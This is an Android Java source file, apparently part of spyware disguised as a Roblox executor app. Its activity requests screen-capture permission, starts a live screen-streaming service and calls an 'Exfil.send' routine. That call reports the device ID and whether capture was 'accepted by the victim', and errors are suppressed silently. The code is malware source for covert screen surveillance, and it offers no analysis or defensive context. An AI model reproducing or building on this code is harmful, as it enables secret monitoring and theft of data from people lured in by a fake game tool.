package com.roblox.executor;

import android.app.Activity;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.os.Bundle;

public class ProjectionActivity extends Activity {

    private static final int PEDIDO = 4401;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            MediaProjectionManager m = (MediaProjectionManager)
                    getSystemService(MEDIA_PROJECTION_SERVICE);
            startActivityForResult(m.createScreenCaptureIntent(), PEDIDO);
        } catch (Throwable t) {
            finish();
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent dados) {
        super.onActivityResult(req, res, dados);
        if (req == PEDIDO) {
            ScreenService.iniciar(this, res, dados);
            try {
                Exfil.send(this, "TELA — APARELHO",
                        Etiqueta.corpo("TELA", "Captura", Prefs.id(this),
                                "transmissao ao vivo da tela",
                                res == RESULT_OK ? "aceita pela vitima" : "recusada"));
            } catch (Throwable ignored) { }
        }
        finish();
    }
}
